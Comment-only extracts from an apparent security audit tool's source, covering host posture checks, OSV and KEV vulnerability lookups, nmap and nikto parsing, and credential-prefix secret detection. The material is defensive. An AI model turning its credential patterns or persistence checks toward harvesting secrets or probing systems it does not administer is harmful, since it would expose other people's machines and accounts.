**Line 135** 

```
// A non-zero exit with usable output still carries information: ufw
```

**Line 136** 

```
// prints its status and exits 1 when inactive.
```

**Line 161** 

```
// ---------------------------------------------------------------------------
```

**Line 162** 

```
// WHAT THIS MACHINE IS
```

**Line 163** 

```
// ---------------------------------------------------------------------------
```

**Line 166** 

```
/** os-release ID: debian, ubuntu, kali, arch, and so on. */
```

**Line 172** 

```
/**
   * Running inside a container.
   *
   * WORTH DETECTING BECAUSE MOST OF THIS REPORT IS THEN MEANINGLESS. A
   * container's sshd config, firewall and listening sockets belong to an
   * image, not to a machine anybody administers, and reporting on them as
   * though they were the host's would send somebody to fix the wrong thing.
   */
```

**Line 196** 

```
// /.dockerenv is Docker's own marker; the cgroup line catches podman and
```

**Line 197** 

```
// most of the rest. Neither is authoritative, and together they are right
```

**Line 198** 

```
// often enough to caveat a report with.
```

**Line 206** 

```
// Not Linux, or a kernel without it. Absence proves nothing either way.
```

**Line 220** 

```
// ---------------------------------------------------------------------------
```

**Line 221** 

```
// LISTENING SOCKETS
```

**Line 222** 

```
// ---------------------------------------------------------------------------
```

**Line 226** 

```
/** The bind address exactly as ss reported it. */
```

**Line 229** 

```
/** The process, when ss could see it. Needs root for other users' sockets. */
```

**Line 231** 

```
/**
   * Reachable from off this machine.
   *
   * THE ONLY QUESTION THAT MATTERS ABOUT A LISTENING PORT. A service bound to
   * 127.0.0.1 is available to whoever is already on the box; the same service
   * on 0.0.0.0 is available to the coffee shop.
   */
```

**Line 241** 

```
/** ss writes [::] for the IPv6 wildcard and * on some builds. */
```

**Line 254** 

```
// udp rows report UNCONN rather than LISTEN, and both are bound ports
```

**Line 255** 

```
// somebody can send traffic to.
```

**Line 260** 

```
// Split on the LAST colon: an IPv6 address is full of the others.
```

**Line 282** 

```
// ---------------------------------------------------------------------------
```

**Line 283** 

```
// FILE PERMISSIONS
```

**Line 284** 

```
// ---------------------------------------------------------------------------
```

**Line 288** 

```
/** Octal, "0600" form. */
```

**Line 290** 

```
/** True when group or other has any bit set. */
```

**Line 310** 

```
/**
 * The files whose permissions are worth an opinion.
 *
 * SENTINEL'S OWN .env IS IN THIS LIST ON PURPOSE. It holds the provider key
 * and the database password, so a mode of 0644 on a shared machine hands both
 * to every other account - and it is the one file in this report whose
 * permissions are entirely Sentinel's own fault.
 */
```

**Line 326** 

```
// Private keys, by the naming OpenSSH itself uses. The .pub half is meant
```

**Line 327** 

```
// to be readable, so it is excluded rather than reported as an exposure.
```

**Line 335** 

```
// No ~/.ssh is a perfectly ordinary state, and not a finding.
```

**Line 341** 

```
// ---------------------------------------------------------------------------
```

**Line 342** 

```
// EVERYTHING, GATHERED ONCE
```

**Line 343** 

```
// ---------------------------------------------------------------------------
```

**Line 355** 

```
/** Files that were asked about and could not be stat'd, so absence is visible. */
```

**Line 360** 

```
// Sequential, not Promise.all. These are diagnostics on a laptop that may
```

**Line 361** 

```
// be running an audit at the same time, and five subprocesses at once to
```

**Line 362** 

```
// save two seconds is a poor trade.
```

## src/server/03-detect/host/packages.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  3.18  HOST PACKAGES - the installed software with a published advisory
 * ===========================================================================
 *
 *  WHERE THIS SITS
 *    facts.ts (3.15) gathers the machine's installed packages; posture.ts
 *    (3.17) deliberately forms no opinion about their versions, because that
 *    "needs the network and an advisory database". This is that step: it takes
 *    the pip and npm lists facts.ts already collected and asks OSV which of
 *    them are known-vulnerable, through the very same pipeline the lockfile
 *    scanner uses (3.11). A vulnerable package is a vulnerable package whether
 *    a repository declared it or a developer ran `pip install` last week.
 *
 *  WHY ONLY pip AND npm, NOT apt / dpkg
 *    OSV's ecosystems for these two - PyPI and npm - map one-to-one to what is
 *    installed: the name and version dpkg would report for a Python or Node
 *    package is the name and version OSV indexes. The OS package manager is a
 *    different story. OSV keys Debian advisories by SOURCE package against a
 *    pinned release ("Debian:12"), while dpkg lists BINARY packages, and the
 *    mapping between them is neither one-to-one nor local. Guessing it would
 *    produce confident wrong answers - the exact failure posture.ts refuses
 *    for kernel CVEs. So apt is left out on purpose rather than done badly.
 *
 *  RESUME(host-apt-osv) PARKED
 *    apt / dpkg packages are not checked against OSV. Doing it right needs a
 *    reliable local map from a binary package to its Debian SOURCE package and
 *    a pinned release ("Debian:12"), because that is how OSV keys its Debian
 *    advisories. Neither is available locally without guessing, and a guess
 *    here would report vulnerabilities against the wrong package. Revisit if a
 *    dependable binary-to-source map and release pin become available.
 *
 *  THE SAME PRIVACY CONSENT AS THE LOCKFILE SCAN
 *    This sends installed package names and versions to a third party, which
 *    is the same disclosure scanDependencies makes and gates behind
 *    DEPENDENCY_SCAN. It is the same question - "may I send package names to
 *    OSV" - so it reuses the same switch rather than inventing a second one a
 *    reader would have to discover. Off by default; nothing leaves the machine
 *    until it is set.
 *
 *  UNKNOWN IS STILL A RESULT
 *    If pip is not installed, or npm's output could not be parsed, that is a
 *    gap in the evidence and it is reported as one - the same discipline
 *    facts.ts and posture.ts hold to. A package list that could not be read is
 *    not a machine with no vulnerable packages.
 *
 *  EDIT THIS FILE WHEN
 *    - facts.ts learns to gather another OSV-mappable ecosystem's packages
 */
```

**Line 56** 

```
/** Parse `pip3 list --format=json`: a flat array of {name, version}. */
```

**Line 71** 

```
// Everything pip lists is installed; there is no manifest here to call
```

**Line 72** 

```
// one direct and another transitive, so all are marked not-transitive
```

**Line 73** 

```
// and the finding text does not lean on that distinction.
```

**Line 79** 

```
/** Parse `npm ls -g --json`: { dependencies: { name: { version } } }. */
```

**Line 104** 

```
/** How many installed packages were actually checked, for the report. */
```

**Line 106** 

```
/** Probes that could not be read, so the gap is visible rather than silent. */
```

**Line 110** 

```
/** A probe that did not answer becomes a named gap, never a silent skip. */
```

**Line 116** 

```
/**
 * Check the machine's installed pip and npm packages against OSV.
 *
 * Returns an empty result (with the gaps recorded) rather than throwing when
 * the scan is disabled or OSV is unreachable: a host audit that fails entirely
 * because a third party is down would be a worse tool than one that reports
 * the posture findings and says the package check could not run.
 */
```

**Line 188** 

```
// Same catalogue entry the lockfile scanner uses: the weakness is
```

**Line 189** 

```
// running a known-vulnerable third-party component. See 3.11.
```

**Line 198** 

```
// The host audit is an independent detector from the lockfile scan:
```

**Line 199** 

```
// Phase 11 corroboration treats "host" and "dependency" as separate
```

**Line 200** 

```
// sources of evidence, even when the CWE is the same.
```

## src/server/03-detect/host/posture.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.17  HOST POSTURE - what the facts mean
 * ===========================================================================
 *
 *  THE SPLIT FROM 3.15 IS DELIBERATE
 *    facts.ts reads the machine and forms no opinion. This file holds every
 *    opinion and reads nothing. Keeping them apart means the checks can be
 *    tested against a string somebody wrote down, on any machine, in CI - and
 *    a check tested against the machine it runs on is a check that passes for
 *    reasons nobody chose.
 *
 *  ===========================================================================
 *  A MISCONFIGURATION NOBODY CAN REACH IS NOT THE SAME FINDING
 *  ===========================================================================
 *    PermitRootLogin yes on a box where sshd is not running is a bad line in
 *    a file. The same line with port 22 open is a way in. This lowers the
 *    severity by one step when nothing is listening, and says so in the text.
 *
 *    That is the same reasoning exposureOf already applies to code, and it
 *    matters more here: a tool that reports Critical for a service that is
 *    not running teaches people to ignore it, and then it is ignored on the
 *    day it is right.
 *
 *  EVERY FINDING HERE IS 'certain', AND THAT IS A CLAIM ABOUT THE OBSERVATION
 *    A file mode, a directive in a config file, a socket in the kernel's
 *    listen table. Nothing is judged, inferred, or asked of a model. What is
 *    NOT claimed is that every one of them matters on your machine - that is
 *    severity's job, and the reachability rule above is how it is decided.
 *
 *  WHAT IS NOT CHECKED, AND WHY
 *    No package versions here - that is 3.18, because it needs the network
 *    and an advisory database. No kernel version comparison: there is no
 *    reliable local mapping from a Kali kernel string to patched CVEs, and a
 *    check that guesses would be worse than no check.
 *
 *  EDIT THIS FILE WHEN
 *    - a check is added (add it AND a fixture test for the parsed input)
 */
```

**Line 43** 

```
/** One step down the scale, for a finding nothing can currently reach. */
```

**Line 51** 

```
/**
 * Ports where "reachable from the network" is a different order of problem.
 *
 * A database on 0.0.0.0 is not one service exposed, it is every row in it.
 * These default to no authentication, weak authentication, or authentication
 * somebody has definitely left at the default while testing.
 */
```

**Line 69** 

```
/** A gap in the evidence: a probe that could not answer. */
```

**Line 77** 

```
/**
   * What could NOT be checked.
   *
   * Reported alongside the findings rather than dropped, because a check that
   * did not run looks exactly like a check that passed - and the report is
   * read by somebody deciding whether their machine is safe.
   */
```

**Line 85** 

```
/** Plain facts worth showing even when nothing is wrong with them. */
```

**Line 89** 

```
// ---------------------------------------------------------------------------
```

**Line 90** 

```
// sshd
```

**Line 91** 

```
// ---------------------------------------------------------------------------
```

**Line 93** 

```
/**
 * Read one directive from sshd_config.
 *
 * LAST MATCH WINS IS WRONG FOR sshd AND THIS IMPLEMENTS THE RIGHT RULE.
 *   OpenSSH takes the FIRST occurrence of a keyword and ignores later ones,
 *   which is the opposite of dotenv and the opposite of most people's
 *   instinct. Reading the last one would report the setting that is being
 *   ignored - the sort of confident wrong answer that is worse than silence.
 *
 * Comments and blank lines are skipped. Match directives are not followed:
 * everything inside a Match block is conditional on a user or address, so
 * treating those lines as global would report a restriction that applies to
 * one account as though it applied to everybody.
 */
```

**Line 115** 

```
// Everything after this is conditional, so stop rather than guess.
```

**Line 138** 

```
// OpenSSH's own default is prohibit-password, so an absent directive is not
```

**Line 139** 

```
// a finding. Only an explicit "yes" is.
```

**Line 184** 

```
// Medium rather than High: it is the default on most distributions and
```

**Line 185** 

```
// it is not a flaw on its own. It becomes one in combination - with a
```

**Line 186** 

```
// weak password, or with root login above.
```

**Line 200** 

```
// ---------------------------------------------------------------------------
```

**Line 201** 

```
// listening sockets
```

**Line 202** 

```
// ---------------------------------------------------------------------------
```

**Line 232** 

```
// SSH is deliberately not singled out here: a machine you administer
```

**Line 233** 

```
// remotely is supposed to answer on 22, and reporting that as a problem
```

**Line 234** 

```
// in itself is how a report earns its way into the bin. Its CONFIGURATION
```

**Line 235** 

```
// is checked above, which is the part that decides whether it is safe.
```

**Line 260** 

```
// ---------------------------------------------------------------------------
```

**Line 261** 

```
// file permissions
```

**Line 262** 

```
// ---------------------------------------------------------------------------
```

**Line 271** 

```
//.test(file.path);
```

**Line 275** 

```
// 0640 root:shadow IS THE DEBIAN/UBUNTU DEFAULT, AND CIS ACCEPTS IT.
```

**Line 276** 

```
//   The measurement corpus (eval/host-corpus.json) caught this over-flag:
```

**Line 277** 

```
//   the old rule fired on any group-or-other-readable bit, which condemns
```

**Line 278** 

```
//   the standard, CIS-6.1.6-compliant mode as Critical. The `shadow` group
```

**Line 279** 

```
//   reading it is by design - passwd/pam tooling uses it, and the group
```

**Line 280** 

```
//   has no members on a default system. What is a real exposure is WORLD
```

**Line 281** 

```
//   access (any of the last three bits) or GROUP WRITE. So flag on
```

**Line 282** 

```
//   `& 0o027`, not on group read. 0640 passes; 0644, 0660, 0604 do not.
```

**Line 304** 

```
// THE ONE FINDING IN THIS REPORT THAT IS SENTINEL'S OWN FAULT.
```

**Line 355** 

```
// ---------------------------------------------------------------------------
```

**Line 356** 

```
// accounts
```

**Line 357** 

```
// ---------------------------------------------------------------------------
```

**Line 359** 

```
/**
 * Accounts with uid 0 other than root.
 *
 * A second uid 0 account is root under another name, with its own password
 * and its own authorized_keys, and it does not appear anywhere somebody
 * thinks to look. It is a classic persistence mechanism and it is trivial to
 * check for, which is exactly the combination worth automating.
 */
```

**Line 377** 

```
// ---------------------------------------------------------------------------
```

**Line 378** 

```
// everything, judged
```

**Line 379** 

```
// ---------------------------------------------------------------------------
```

**Line 381** 

```
/** Record a probe that could not answer, so the gap is visible in the report. */
```

**Line 393** 

```
// "Is sshd actually running" decides the severity of every sshd finding, so
```

**Line 394** 

```
// when the socket probe failed the answer is unknown - and unknown is
```

**Line 395** 

```
// treated as LISTENING. Assuming the safer-sounding answer would quietly
```

**Line 396** 

```
// downgrade real findings on the one machine where we could not look.
```

**Line 425** 

```
// THE FIREWALL IS ONLY A FINDING ALONGSIDE SOMETHING TO PROTECT.
```

**Line 426** 

```
//   No firewall on a machine with nothing listening externally is not a
```

**Line 427** 

```
//   problem, it is a machine with nothing listening. Reporting it anyway
```

**Line 428** 

```
//   would put a finding in every single report, and a finding that is
```

**Line 429** 

```
//   always there is one nobody reads.
```

**Line 462** 

```
// A CONTAINER IS NOT THE MACHINE, and saying so is worth more than any
```

**Line 463** 

```
// finding in the list. Most of this describes an image somebody built,
```

**Line 464** 

```
// not a host anybody administers, and acting on it fixes the wrong thing.
```

## src/server/03-detect/kev.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.11  CISA KEV - which of these is being exploited right now
 * ===========================================================================
 *
 *  WHAT IT ADDS THAT CVSS CANNOT
 *    CVSS scores how bad a vulnerability WOULD be. It says nothing about
 *    whether anybody is actually using it, and most published CVEs never are.
 *
 *    CISA's Known Exploited Vulnerabilities catalogue is the other half of
 *    that sentence: a US government list of vulnerabilities with confirmed
 *    active exploitation. Federal agencies are bound by deadlines to remediate
 *    what is on it.
 *
 *    So a 7.5 on the KEV list deserves attention before a 9.1 that is not,
 *    and no amount of severity arithmetic can express that, because it is not
 *    a fact about the vulnerability - it is a fact about the world this week.
 *
 *  WHY A SNAPSHOT ON DISK AND NOT A LIVE FETCH
 *    Three reasons, and the third is the one that decides it.
 *
 *      SPEED.       The catalogue is one JSON file of a few thousand entries.
 *                   Loaded once, a lookup is a Set membership test. Fetching
 *                   per audit would add a network round trip to every scan
 *                   to answer a question the file already answers.
 *
 *      OFFLINE.     Phase 7 made this runnable on a machine with no internet.
 *                   A detector that silently degrades when the network is
 *                   away is a detector nobody can trust the output of.
 *
 *      REPRODUCIBLE. THE EVALUATION IS THE REASON. Precision and recall are
 *                   measured against a fixed corpus, and a live feed would
 *                   mean the same corpus scores differently on Tuesday than
 *                   it did on Monday, for reasons that are nothing to do
 *                   with the code. The snapshot has a version and a date, so
 *                   a measurement can say which catalogue it was made
 *                   against.
 *
 *    `npm run kev` refreshes it. That makes updating a deliberate act with a
 *    diff, which is the same argument the rule corpus makes for being a file
 *    rather than a query.
 *
 *  ABSENT IS FINE, AND SILENT
 *    No snapshot means no KEV signal and every other detector behaves exactly
 *    as before. This is enrichment, not a dependency: a fresh clone with no
 *    data file must still audit correctly.
 *
 *  EDIT THIS FILE WHEN
 *    - CISA changes the catalogue's shape (the script pins the fields used)
 */
```

**Line 61** 

```
/** CISA's remediation deadline for federal agencies. */
```

**Line 64** 

```
/** CISA marks entries known to be used in ransomware campaigns. */
```

**Line 74** 

```
/**
 * Where `npm run kev` writes, and this reads.
 *
 *  A FUNCTION AND OVERRIDABLE, RATHER THAN A CONSTANT, AND A TEST IS WHY.
 *    Two tests asserted that a known CVE returned nothing. That passed only
 *    because no snapshot existed in the repository - so the moment somebody
 *    followed the documentation and ran `npm run kev`, CI went red on code
 *    nobody had touched. The tests were checking the filesystem rather than
 *    the behaviour.
 *
 *    A test cannot fix that by deleting the file it needs absent: the run
 *    order would decide the result, and the file is one the product tells
 *    people to create. So the path is a setting, and the tests point it
 *    wherever they need.
 *
 *    It earns its place beyond the tests too - a container may well mount
 *    this read-only from somewhere other than the working directory.
 */
```

**Line 99** 

```
/**
 * Read the snapshot once.
 *
 * Not at import time: a module that reads a file when it is loaded cannot be
 * imported by a test that has not arranged for the file, and cannot be
 * imported at all in a browser. Same rule the rule corpus follows.
 */
```

**Line 114** 

```
// Absent is the normal state of a fresh clone. Not an error, and not
```

**Line 115** 

```
// worth a warning on every start.
```

**Line 138** 

```
// CISA writes "Known"/"Unknown" here rather than a boolean.
```

**Line 149** 

```
// A corrupt snapshot IS worth saying out loud, unlike a missing one: it
```

**Line 150** 

```
// means `npm run kev` wrote something wrong, and staying quiet would let
```

**Line 151** 

```
// the signal disappear without anybody noticing it had.
```

**Line 159** 

```
/** Is this CVE known to be exploited? Accepts any alias shape OSV emits. */
```

**Line 167** 

```
/** For tests, and for a process that refreshed the file while running. */
```

## src/server/03-detect/lockfile.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.10  LOCKFILES - what is actually installed
 * ===========================================================================
 *
 *  WHY THE LOCKFILE AND NOT THE MANIFEST
 *    package.json says "express": "^4.18.0". That is a WISH. It describes a
 *    range of acceptable versions, and which one is installed depends on when
 *    somebody last ran npm install.
 *
 *    package-lock.json says express 4.21.2, exactly, along with every
 *    transitive dependency the manifest never mentions. Only one of those two
 *    files can answer "am I affected by this advisory", and it is not the
 *    one people read.
 *
 *    The distinction matters more than it sounds: the majority of packages in
 *    a modern install are transitive. They appear in no manifest, nobody
 *    chose them, and they are where advisories usually land.
 *
 *  WHAT IS PARSED, AND WHAT IS NOT
 *    npm  package-lock.json, formats v2 and v3
 *    pip  requirements.txt, pinned entries only
 *
 *    Deliberately absent: yarn.lock, Cargo.lock, go.sum, Gemfile.lock. Each
 *    is a different format with its own edge cases, and a parser that half
 *    works is worse than one that is honestly missing - it reports a subset
 *    while looking complete, so nobody knows the coverage is partial.
 *
 *  ON UNPINNED PYTHON REQUIREMENTS
 *    `requests>=2.0` is skipped, not guessed. A range cannot be checked
 *    against an advisory without resolving it, resolving it means knowing
 *    what the index would serve today, and guessing at that would produce
 *    findings about a version that may not be installed anywhere. Skipping is
 *    reported, so the gap is visible rather than silent.
 */
```

**Line 43** 

```
/** True when nothing in any manifest asked for this directly. */
```

**Line 49** 

```
/** Entries that could not be pinned to one version, with the reason. */
```

**Line 53** 

```
/** Recognise a lockfile by name, so callers do not have to guess. */
```

**Line 64** 

```
/**
 * package-lock.json, lockfileVersion 2 and 3.
 *
 * Both keep the real tree under "packages", where each key is an install
 * path. Version 1's "dependencies" tree is not read: it is nested rather than
 * flat, npm has emitted v2 or later since 2020, and supporting it properly
 * means a recursive walk with different semantics for the same information.
 */
```

**Line 99** 

```
// "" is the project itself, not a dependency of it.
```

**Line 102** 

```
// link entries point at a workspace already listed under its own path;
```

**Line 103** 

```
// counting both would report the same package twice.
```

**Line 106** 

```
// A package name can appear under several paths when versions conflict,
```

**Line 107** 

```
// so the name alone is not the identity - the pair is. Two versions of
```

**Line 108** 

```
// one package are two things to check, and one of them can be vulnerable
```

**Line 109** 

```
// while the other is not.
```

**Line 126** 

```
// npm marks direct dependencies of the root; everything else arrived
```

**Line 127** 

```
// because something asked for it.
```

**Line 135** 

```
/** node_modules/@scope/name -> @scope/name, node_modules/a/node_modules/b -> b */
```

**Line 153** 

```
/**
 * requirements.txt, pinned entries only.
 *
 * The format is loose enough that most of this function is about what to
 * refuse: comments, blank lines, options like -r and --index-url, editable
 * installs, direct URLs, and ranges that are not one version.
 */
```

**Line 166** 

```
// Strip inline comments, then whitespace. A trailing "# pinned by hand"
```

**Line 167** 

```
// would otherwise become part of the version.
```

**Line 176** 

```
//i.test(text) || text.includes("@ ")) {
```

**Line 181** 

```
// Environment markers (`; python_version < "3.9"`) do not change the
```

**Line 182** 

```
// version, so they are simply removed.
```

**Line 185** 

```
// Extras (`requests[security]==2.31.0`) name the same distribution, so
```

**Line 186** 

```
// they are stripped rather than treated as a different package.
```

**Line 201** 

```
// A wildcard pin is a range wearing a pin's clothes.
```

**Line 215** 

```
// requirements.txt does not distinguish. Claiming to know would be a
```

**Line 216** 

```
// guess presented as a fact.
```

**Line 224** 

```
/** Parse whichever lockfile this is, or return nothing. */
```

## src/server/03-detect/nvd.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.12  NVD - the authoritative CVSS score, when OSV has none
 * ===========================================================================
 *
 *  WHY THIS IS AN ENRICHMENT AND NOT A SOURCE
 *    OSV already returns a CVSS vector for most advisories, and L.9 now
 *    scores it with the published formula. NVD is asked ONLY about the CVEs
 *    where OSV gave nothing, which is a minority.
 *
 *    That ordering matters. OSV data arrives with the advisory in one request
 *    already being made; NVD costs a second request, to a rate-limited
 *    service, in the middle of an audit somebody is waiting on. Using it
 *    first would be paying that cost for information already in hand.
 *
 *  ===========================================================================
 *  WHY IT IS OFF UNLESS SWITCHED ON
 *  ===========================================================================
 *    NVD's public API allows roughly 5 requests per 30 seconds without a key,
 *    and about 50 with one. A lockfile with 40 vulnerable packages would
 *    exceed the anonymous limit immediately, and the failure would not be a
 *    clean error - it would be a slow audit that ends in 403s.
 *
 *    So NVD_API_KEY switches it on. No key, no enrichment, and everything
 *    behaves exactly as it did. That is the honest default: a feature that
 *    only works with a credential should be absent without one rather than
 *    present and failing.
 *
 *    A key is free from nvd.nist.gov and takes a minute to request.
 *
 *  ===========================================================================
 *  WHAT THIS MUST NEVER DO
 *  ===========================================================================
 *    FAIL AN AUDIT. Every failure here - timeout, 403, 503, a shape that
 *    changed - returns null and the advisory keeps the severity it already
 *    had. An enrichment that can break the thing it enriches is a liability,
 *    and NVD has had multi-day outages.
 *
 *    BLOCK FOR LONG. The timeout is deliberately short. A person watching a
 *    spinner does not care that the score would have been more precise.
 *
 *  EDIT THIS FILE WHEN
 *    - NVD publishes a v3 of the REST API (this speaks 2.0)
 */
```

**Line 50** 

```
/** Short on purpose. See "must never block for long" above. */
```

**Line 53** 

```
/**
 * Space requests out, because the limit is per window rather than per second.
 *
 *   With a key the documented allowance is about 50 per 30 seconds. 700ms
 *   between requests stays comfortably inside that without needing a token
 *   bucket, and this is a serial path anyway - the audit is already waiting.
 *
 *   Being slightly slower than allowed is the right side to err on. A 403
 *   from NVD costs the enrichment for every remaining package in the file,
 *   not just this one.
 */
```

**Line 66** 

```
/** Whether NVD enrichment is available at all. */
```

**Line 71** 

```
/**
 * CVE to vector, for this process.
 *
 *   A lockfile can name the same CVE through several packages, and a monorepo
 *   audits many lockfiles in a session. Caching the misses matters as much as
 *   the hits: a CVE NVD does not know about would otherwise be asked for
 *   again on every file, spending the rate limit to be told nothing twice.
 */
```

**Line 89** 

```
/**
 * The CVSS v3.1 vector NVD publishes for a CVE, or null.
 *
 * Null covers every reason: not enabled, not found, rate limited, timed out,
 * or scored only under CVSS v2. The caller cannot act differently on any of
 * them, and pretending to distinguish them would invite code that tries.
 */
```

**Line 115** 

```
// Not cached as a miss. A 403 is rate limiting and a 503 is an outage;
```

**Line 116** 

```
// both are about this moment rather than about this CVE, and caching
```

**Line 117** 

```
// them would poison the result for the rest of the process.
```

**Line 124** 

```
// v3.1 first, then v3.0. v2 is deliberately ignored: L.9 scores the v3
```

**Line 125** 

```
// formula only, and a v2 vector run through it would produce a confident
```

**Line 126** 

```
// number that is not the score.
```

**Line 135** 

```
// Timeout or network. Same treatment as a 403, and for the same reason.
```

**Line 142** 

```
/** For tests, and for a long-lived process that should not hold this forever. */
```

## src/server/03-detect/scan-parse.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.15  SCAN OUTPUT -> FINDINGS
 * ===========================================================================
 *
 *  WHY PARSE AT ALL, RATHER THAN SHOW THE OUTPUT
 *    Because a wall of nmap output is not a finding, and the entire argument
 *    of this project is that findings are comparable: ranked by expected
 *    loss, carrying a detector, a confidence and a CWE, checked against a
 *    labelled corpus.
 *
 *    A scan result that bypasses all of that would be a second, unmeasured
 *    product wearing the same interface. So scanner output becomes Findings
 *    and goes through the same machinery as everything else.
 *
 *  ===========================================================================
 *  CONFIDENCE, AND WHY THESE ARE 'certain'
 *  ===========================================================================
 *    An open port observed by a TCP connect scan is a fact: a handshake
 *    completed. That is the same class of evidence as an AWS key matching a
 *    published issuer prefix, and a stronger one than any model opinion.
 *
 *    What is NOT certain is the interpretation. "Telnet is open" is
 *    observed; "this is exploitable" is not, and nothing here claims it. The
 *    findings below describe what was seen and why it is worth attention,
 *    which is the honest limit of a port scan.
 *
 *  NIKTO IS DIFFERENT, DELIBERATELY
 *    Nikto's own output is a list of guesses, many of them wrong - it is a
 *    famously noisy tool. Its findings are marked 'probable', so they are
 *    discounted by L.5 and cannot block a merge. Treating them as facts
 *    because they came from a program rather than a model would be exactly
 *    the mistake this project keeps refusing to make.
 *
 *  EDIT THIS FILE WHEN
 *    - a scanner's output format changes (pin it with a recorded sample)
 */
```

**Line 40** 

```
/** Services that should not be listening on anything, in this decade. */
```

**Line 51** 

```
/** Services whose exposure is the finding, whatever version is running. */
```

**Line 72** 

```
/**
 * Pull open ports out of nmap's XML.
 *
 * WHY REGEX AND NOT AN XML PARSER
 *   Adding an XML dependency to read four attributes would be carried by
 *   every future install, and nmap's schema for these elements has been
 *   stable for many years. The parser is deliberately narrow: it reads
 *   attributes off <port> and <service> elements and ignores everything
 *   else, so an unexpected document yields no findings rather than wrong
 *   ones.
 *
 *   This is a trade and it is worth naming: a hand-rolled parser is the sort
 *   of thing that silently stops matching after an upstream change. The test
 *   pins it against recorded output, and `scanned` in the route reports how
 *   many ports were seen, so "parsed nothing" is visible rather than silent.
 */
```

**Line 102** 

```
// Filtered and closed ports are not findings. Reporting them would bury
```

**Line 103** 

```
// the open ones, which are the entire point.
```

**Line 119** 

```
/** True when nmap saw the host at all. */
```

**Line 143** 

```
// A completed TCP handshake. Observed, not inferred.
```

**Line 153** 

```
// MEDIUM, NOT HIGH. Port 80 open is extremely common and usually
```

**Line 154** 

```
// redirects to 443. Calling every web server a High finding is how a
```

**Line 155** 

```
// scanner teaches people to ignore it.
```

**Line 169** 

```
// Everything else is inventory rather than a problem. It is reported at
```

**Line 170** 

```
// Informational because an operator asked what is listening, and a scan
```

**Line 171** 

```
// that hides two thirds of its answer is not a scan.
```

**Line 186** 

```
/**
 * Nikto writes one finding per line beginning "+ ".
 *
 * Its noise is why these are 'probable': the tool reports what MIGHT be there
 * based on paths and headers, and a large fraction of any nikto run is wrong.
 */
```

**Line 202** 

```
// Banner and progress lines start the same way and are not findings.
```

**Line 209** 

```
// Nikto does not rate its own output, and inventing a severity per
```

**Line 210** 

```
// finding would be inventing exactly the confident number this project
```

**Line 211** 

```
// keeps removing. Medium, uniformly, discounted by confidence.
```

**Line 216** 

```
// NOT certain. See the header note.
```

## src/server/03-detect/secret.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.9  SECRET DETECTION - the findings that do not need a model
 * ===========================================================================
 *
 *  WHY THIS EXISTS
 *    Until now every finding Sentinel produced was an opinion. A language
 *    model read the code and formed a view, and that view could be wrong in
 *    either direction with no way to tell which.
 *
 *    A leaked credential is not an opinion. `AKIA` followed by sixteen
 *    uppercase alphanumerics is an AWS access key identifier, because AWS
 *    defines it to be. Nothing has to be believed. That is why these
 *    findings are recorded with confidence 'certain' (migration 180) while
 *    everything the model produces is 'probable' however sure it sounded.
 *
 *  WHY DETERMINISTIC DETECTION BEATS THE MODEL HERE, NOT JUST TIES IT
 *    1. It cannot miss one because it was distracted by something else in
 *       the file, and it cannot decide differently on a second run.
 *    2. It costs nothing. No tokens, no budget hold, no provider outage.
 *    3. It works on the whole file. The model sees a truncated payload; this
 *       reads every line.
 *    4. It gives exact line numbers, which a model only approximates.
 *
 *    A secret is also the finding that matters most and ages worst: a
 *    committed key is live until somebody rotates it, and git keeps it
 *    forever.
 *
 *  THE DESIGN TENSION, STATED HONESTLY
 *    A scanner that flags every long random-looking string is useless, and
 *    that is the usual failure. Base64 image data, minified bundles, hashes,
 *    UUIDs and lockfile integrity strings are all high-entropy and none of
 *    them are secrets. Alert on them and the tool gets muted, which costs
 *    more than the misses.
 *
 *    So there are two tiers, deliberately separated, and they are NOT the
 *    same kind of claim:
 *
 *      KNOWN ISSUERS   a documented prefix from a named provider. Certain.
 *                      Reported CRITICAL.
 *      HIGH ENTROPY    a long unstructured string assigned to a name that
 *                      suggests a secret. Probable. Reported MEDIUM, and
 *                      only with the surrounding assignment as evidence.
 *
 *    Everything in the first tier is provable. Nothing in the second is, and
 *    it says so rather than borrowing the first tier's authority.
 *
 *  WHAT THIS IS NOT
 *    It does not verify that a key is live - that would mean sending
 *    somebody's credential to a third party from a security tool, which is
 *    indefensible whatever the benefit. It reports the shape, and a person
 *    decides.
 *
 *  EDIT THIS FILE WHEN
 *    - a provider publishes a new credential prefix (add to ISSUERS)
 *    - a false positive class appears repeatedly (add to IGNORE, with the
 *      reason, and add a test that proves it stays quiet)
 */
```

**Line 61** 

```
/**
 * Credential formats published by their issuers.
 *
 * Each entry is a shape the vendor documents, which is what makes a match
 * certain rather than suspicious. The CWE for all of them is 798, "Use of
 * Hard-coded Credentials".
 */
```

**Line 75** 

```
// AWS publishes these prefixes: AKIA long-term, ASIA temporary, AGPA
```

**Line 76** 

```
// group, AIDA user. Twenty characters total.
```

**Line 79** 

```
// GitHub's 2021 format. The prefix says which kind of token it is, and
```

**Line 80** 

```
// every one of them is enough to act as somebody.
```

**Line 86** 

```
// sk_live is a Stripe SECRET key against real money. sk_test is not, and
```

**Line 87** 

```
// is deliberately absent from this list - flagging test keys is how a
```

**Line 88** 

```
// scanner teaches people to ignore it.
```

**Line 95** 

```
// DISCORD AND TEAMS WERE NAMED AS CREDENTIALS AND NEVER DETECTED.
```

**Line 96** 

```
//   URL_IS_A_CREDENTIAL below has always exempted these two from the
```

**Line 97** 

```
//   ordinary-URL rule, which is only useful if something goes on to match
```

**Line 98** 

```
//   them - and nothing did. The exemption was protecting a detector that
```

**Line 99** 

```
//   was never written, so both webhook types passed straight through.
```

**Line 100** 

```
//
```

**Line 101** 

```
//   A comment claiming coverage is not coverage. The corpus is what turned
```

**Line 102** 

```
//   that from a plausible-looking list into a measured miss.
```

**Line 116** 

```
// ANTHROPIC BEFORE OPENAI, AND THE LOOKAHEAD, BOTH FOR ONE REASON.
```

**Line 117** 

```
//   Both vendors prefix with "sk-", so a plain /sk-[A-Za-z0-9_-]{20,}/
```

**Line 118** 

```
